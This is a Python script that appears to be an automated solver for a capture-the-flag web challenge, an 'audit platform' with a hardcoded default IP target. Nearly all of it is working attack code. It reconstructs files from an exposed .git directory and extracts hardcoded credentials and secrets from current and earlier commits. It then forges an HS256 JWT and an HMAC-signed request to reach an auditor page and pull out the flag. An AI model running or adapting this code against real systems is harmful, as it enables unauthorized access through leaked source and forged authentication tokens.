import argparse
import base64
import hashlib
import hmac
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib
from typing import Dict, Optional, Tuple


def b64u_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_decode(data: str) -> bytes:
    return base64.urlsafe_b64decode(data + "=" * ((4 - len(data) % 4) % 4))


class NightAuditSolver:
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip("/")

    def fetch(
        self,
        path: str,
        data: Optional[bytes] = None,
        headers: Optional[Dict[str, str]] = None,
    ) -> Tuple[int, dict, bytes]:
        req = urllib.request.Request(f"{self.base_url}{path}", data=data, headers=headers or {})
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.getcode(), dict(resp.headers), resp.read()

    def git_object(self, sha1: str) -> Tuple[str, bytes]:
        _code, _headers, raw = self.fetch(f"/.git/objects/{sha1[:2]}/{sha1[2:]}")
        data = zlib.decompress(raw)
        nul = data.index(b"\x00")
        kind = data[:nul].decode().split(" ", 1)[0]
        return kind, data[nul + 1 :]

    @staticmethod
    def parse_tree(body: bytes):
        idx = 0
        while idx < len(body):
            sp = body.index(b" ", idx)
            mode = body[idx:sp].decode()
            nul = body.index(b"\x00", sp)
            name = body[sp + 1 : nul].decode()
            sha1 = body[nul + 1 : nul + 21].hex()
            yield mode, name, sha1
            idx = nul + 21

    def blob_from_commit(self, commit_sha: str, filename: str) -> str:
        kind, body = self.git_object(commit_sha)
        if kind != "commit":
            raise RuntimeError(f"{commit_sha} is not a commit object")
        commit_text = body.decode("utf-8", "replace")
        tree_sha = next(line.split()[1] for line in commit_text.splitlines() if line.startswith("tree "))
        kind, tree = self.git_object(tree_sha)
        if kind != "tree":
            raise RuntimeError(f"{tree_sha} is not a tree object")
        for _mode, name, sha1 in self.parse_tree(tree):
            if name == filename:
                kind, blob = self.git_object(sha1)
                if kind != "blob":
                    raise RuntimeError(f"{filename} is not a blob object")
                return blob.decode("utf-8", "replace")
        raise RuntimeError(f"{filename} not found in commit {commit_sha}")

    @staticmethod
    def hs256_jwt(payload: dict, secret: str) -> str:
        header = {"alg": "HS256", "typ": "JWT"}
        signing = (
            f"{b64u_encode(json.dumps(header, separators=(',', ':')).encode())}."
            f"{b64u_encode(json.dumps(payload, separators=(',', ':')).encode())}"
        ).encode()
        sig = hmac.new(secret.encode(), signing, hashlib.sha256).digest()
        return signing.decode() + "." + b64u_encode(sig)

    def normal_login_token(self, username: str, password: str) -> str:
        cookie_processor = urllib.request.HTTPCookieProcessor()
        opener = urllib.request.build_opener(cookie_processor)
        form = urllib.parse.urlencode({"username": username, "password": password}).encode()
        req = urllib.request.Request(
            f"{self.base_url}/login",
            data=form,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        with opener.open(req, timeout=15) as resp:
            _ = resp.read()
        cookies = cookie_processor.cookiejar
        for cookie in cookies:
            if cookie.name == "audit_token":
                return cookie.value
        raise RuntimeError("login response did not set audit_token")

    def run(self) -> str:
        _code, _headers, main_js_raw = self.fetch("/static/main.js")
        main_js = main_js_raw.decode("utf-8", "replace")
        if "/.git/HEAD" not in main_js:
            raise RuntimeError("front-end hint /.git/HEAD not found")

        _code, _headers, head_raw = self.fetch("/.git/HEAD")
        ref = head_raw.decode().strip().split(" ", 1)[1]
        _code, _headers, commit_raw = self.fetch(f"/.git/{ref}")
        latest_commit = commit_raw.decode().strip()

        latest_src = self.blob_from_commit(latest_commit, "legacy_probe_stub.py")
        parent_commit = re.search(r"parent ([0-9a-f]{40})", self.git_object(latest_commit)[1].decode("utf-8", "replace"))
        if not parent_commit:
            raise RuntimeError("parent commit not found")
        old_src = self.blob_from_commit(parent_commit.group(1), "legacy_probe_stub.py")

        username, password = re.search(
            r'DEFAULT_AUDITOR\s*=\s*\("([^"]+)",\s*"([^"]+)"\)',
            latest_src,
        ).groups()
        jwt_secret = re.search(r'INTERNAL_DEV_SECRET\s*=\s*"([^"]+)"', latest_src).group(1)
        server_secret = re.search(r'SERVER_SECRET\s*=\s*"([^"]+)"', old_src).group(1)
        node_id = re.search(r'AUDIT_NODE\s*=\s*"([^"]+)"', old_src).group(1)
        issuer = "夜班审计台"

        normal = self.normal_login_token(username, password)
        parts = normal.split(".")
        if len(parts) != 3:
            raise RuntimeError("unexpected JWT format from normal login")
        normal_payload = json.loads(b64u_decode(parts[1]).decode("utf-8", "replace"))
        issuer = normal_payload.get("iss", issuer)

        now = int(time.time())
        forged = self.hs256_jwt(
            {
                "sub": username,
                "role": "auditor",
                "iat": now,
                "exp": now + 1800,
                "iss": issuer,
            },
            jwt_secret,
        )
        ts = str(now)
        sign = hmac.new(server_secret.encode(), f"{node_id}:{ts}".encode(), hashlib.sha256).hexdigest()
        body = urllib.parse.urlencode({"node_id": node_id, "ts": ts, "sign": sign}).encode()
        _code, _headers, page = self.fetch(
            "/auditor/nodes",
            data=body,
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "Cookie": f"audit_token={forged}",
            },
        )
        text = page.decode("utf-8", "replace")
        match = re.search(r"ISCC\{[^}]+\}", text)
        if not match:
            raise RuntimeError("flag not found in auditor response")
        return match.group(0)


def main() -> int:
    parser = argparse.ArgumentParser(description="Night audit platform one-click solver")
    parser.add_argument(
        "--base",
        default="http://39.105.213.28:49106",
        help="target base URL, default: %(default)s",
    )
    args = parser.parse_args()

    try:
        flag = NightAuditSolver(args.base).run()
    except urllib.error.URLError as exc:
        print(f"[!] network error: {exc}", file=sys.stderr)
        return 1
    except Exception as exc:
        print(f"[!] solve failed: {exc}", file=sys.stderr)
        return 1

    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
